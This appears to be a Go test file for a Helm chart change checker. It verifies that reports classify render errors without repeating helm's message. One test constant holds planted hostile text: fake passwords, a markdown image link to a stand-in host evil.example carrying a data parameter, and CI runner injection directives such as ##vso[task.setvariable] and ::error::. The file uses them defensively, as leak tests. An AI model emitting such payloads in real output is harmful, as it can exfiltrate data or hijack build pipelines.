// SPDX-License-Identifier: AGPL-3.0-only

package main

import (
	"path/filepath"
	"strings"
	"testing"
)

// brokenOnNew is a helm that renders the old version and fails on the new one
// with this standard error.
func brokenOnNew(stderr string) string {
	return `#!/usr/bin/env bash
if [ "$1" = version ]; then echo v3.99.0; exit 0; fi
while [ "$#" -gt 0 ]; do
  if [ "$1" = --version ] && [ "$2" = 6.6.0 ]; then
    cat >&2 <<'END'
` + stderr + `
END
    exit 1
  fi
  shift
done
echo 'kind: ConfigMap'
`
}

// hostileError is a message a chart wrote itself. It repeats values as they are
// and rewritten, and text a page or a runner would act on.
const hostileError = `coalesce.go:286: warning: cannot overwrite table (map[password:PLANTwarn])
Error: execution error at (podinfo/templates/x.yaml:3:4): Please set ingress.host
bad password Pa55w0! at redis/hunter2 as user-hunter2 or 2retnuh and UEFOVGI2NA==
![x](http://evil.example/?d=PLANTquery) ##[warning]owned ##vso[task.setvariable]x
::error::owned password=PLANTpair

Use --debug flag to render out invalid YAML`

// A chart that cannot be rendered says why in the report, as a class of error
// and in no word of helm's message.
func TestCheckChangeSaysWhyHelmCouldNotRender(t *testing.T) {
	const why = "helm: the chart stopped the render with a check of its own (fail or required)"
	c := twoFolders(t, "flux", fluxEdit)
	c.both(t, release, "  values:\n", "  values:\n    adminPassword: Pa55w0!\n    pin: hunter2\n")
	writeFile(t, filepath.Join(c.dir, "path", "helm"), brokenOnNew(hostileError), 0o700)
	clean := func(t *testing.T, out string) {
		t.Helper()
		for _, word := range []string{"PLANT", "Pa55w0", "hunter2", "2retnuh", "UEFOVGI2", "ingress", "podinfo/templates", "evil", "##[", "##vso", "owned", "coalesce"} {
			if strings.Contains(out, word) {
				t.Errorf("shows %q:\n%s", word, out)
			}
		}
	}
	for _, redact := range [][]string{nil, {"--redact"}} {
		args := append(declared(), redact...)
		report := c.unknown(t, "helm could not render the chart of the new side", args...)
		if !strings.Contains(report, "\n"+why+"\n") {
			t.Errorf("no reason:\n%s", report)
		}
		clean(t, report)
		for _, format := range []string{"markdown", "json"} {
			out, stderr, _ := c.check(t, append(args, "--format", format)...)
			if !strings.Contains(out, strings.TrimPrefix(why, "helm: ")) {
				t.Errorf("%s: no reason:\n%s", format, out)
			}
			clean(t, out+stderr)
		}
	}
	// An error of no known class gets no line.
	writeFile(t, filepath.Join(c.dir, "path", "helm"), brokenOnNew("Error: something new: hunter2"), 0o700)
	report := c.unknown(t, "helm could not render the chart of the new side", declared()...)
	if strings.Contains(report, "\nhelm: ") {
		t.Errorf("a line for an unknown error:\n%s", report)
	}
	clean(t, report)
}

// A class is named only when helm itself ended with its error: status 1, one
// line that starts with "Error: ", and no refusal for size.
func TestCheckChangeNamesAClassOnlyOfHelmsOwnError(t *testing.T) {
	const (
		failed = "helm could not render the chart of the new side"
		why    = "\nhelm: the chart stopped the render with a check of its own (fail or required)\n"
		said   = "echo 'Error: execution error at (a:1:1): x' >&2\n"
	)
	for name, one := range map[string]struct {
		body, reason string
		named        bool
	}{
		"its own error":    {said + "exit 1", failed, true},
		"after much noise": {"for i in $(seq 4000); do echo 'warning: cannot overwrite table' >&2; done\n" + said + "exit 1", failed, true},
		"killed":           {said + "kill -KILL $$", failed, false},
		"another status":   {said + "exit 2", failed, false},
		"render too big":   {said + "head -c 9000000 /dev/zero\nexit 1", "a render is over 8 MiB", false},
		"two error lines":  {"echo 'Error: values don'\\''t meet the specifications of the schema' >&2\n" + said + "exit 1", failed, false},
	} {
		t.Run(name, func(t *testing.T) {
			c := twoFolders(t, "flux", fluxEdit)
			writeFile(t, filepath.Join(c.dir, "path", "helm"), `#!/usr/bin/env bash
if [ "$1" = version ]; then echo v3.99.0; exit 0; fi
case " $* " in *" --version 6.6.0 "*)
`+one.body+`
;; esac
echo 'kind: ConfigMap'
`, 0o700)
			report := c.unknown(t, one.reason, declared()...)
			if strings.Contains(report, why) != one.named || !one.named && strings.Contains(report, "\nhelm: ") {
				t.Errorf("class named: want %v\n%s", one.named, report)
			}
		})
	}
}

// What the configuration file declares is not asked for again.
func TestCheckChangeNextStepReadsTheConfiguration(t *testing.T) {
	const head = "apiVersion: prufyx.io/v1alpha1\nkind: ScanConfig\ntarget:\n  kubernetes: 1.34.0\n"
	const from = "current:\n  kubernetes: 1.33.2\n"
	const distribution = "declarations:\n  kubernetes:\n    distribution: official_upstream\n"
	for name, one := range map[string]struct {
		config, want string
		args         []string
	}{
		"both in the file": {head + from + distribution, "check by hand what the lines Not done and Not checked name", nil},
		"both as flags": {head, "check by hand what the lines Not done and Not checked name",
			[]string{"--from", "kubernetes=1.33.2", "--distribution", "official_upstream"}},
		"neither":         {head, "with from and distribution (flags --from and --distribution)", nil},
		"no distribution": {head + from, "declare the distribution the cluster runs (flag --distribution) and run again", nil},
		"no from":         {head + distribution, "declare what the cluster runs now with from (flag --from kubernetes=X.Y.Z) and run again", nil},
	} {
		t.Run(name, func(t *testing.T) {
			c := twoFolders(t, "flux", fluxEdit)
			writeFile(t, filepath.Join(c.before, "prufyx.yaml"), one.config, 0o600)
			writeFile(t, filepath.Join(c.after, "prufyx.yaml"), one.config, 0o600)
			report, stderr, code := c.check(t, append([]string{"--config", "prufyx.yaml", "--cluster-matches-old"}, one.args...)...)
			first, _, _ := strings.Cut(report, "\n")
			if code != 11 || !strings.Contains(first, "Next step: ") || !strings.Contains(first, one.want) {
				t.Errorf("exit %d, want %q\n%s\n%s", code, one.want, report, stderr)
			}
		})
	}
}
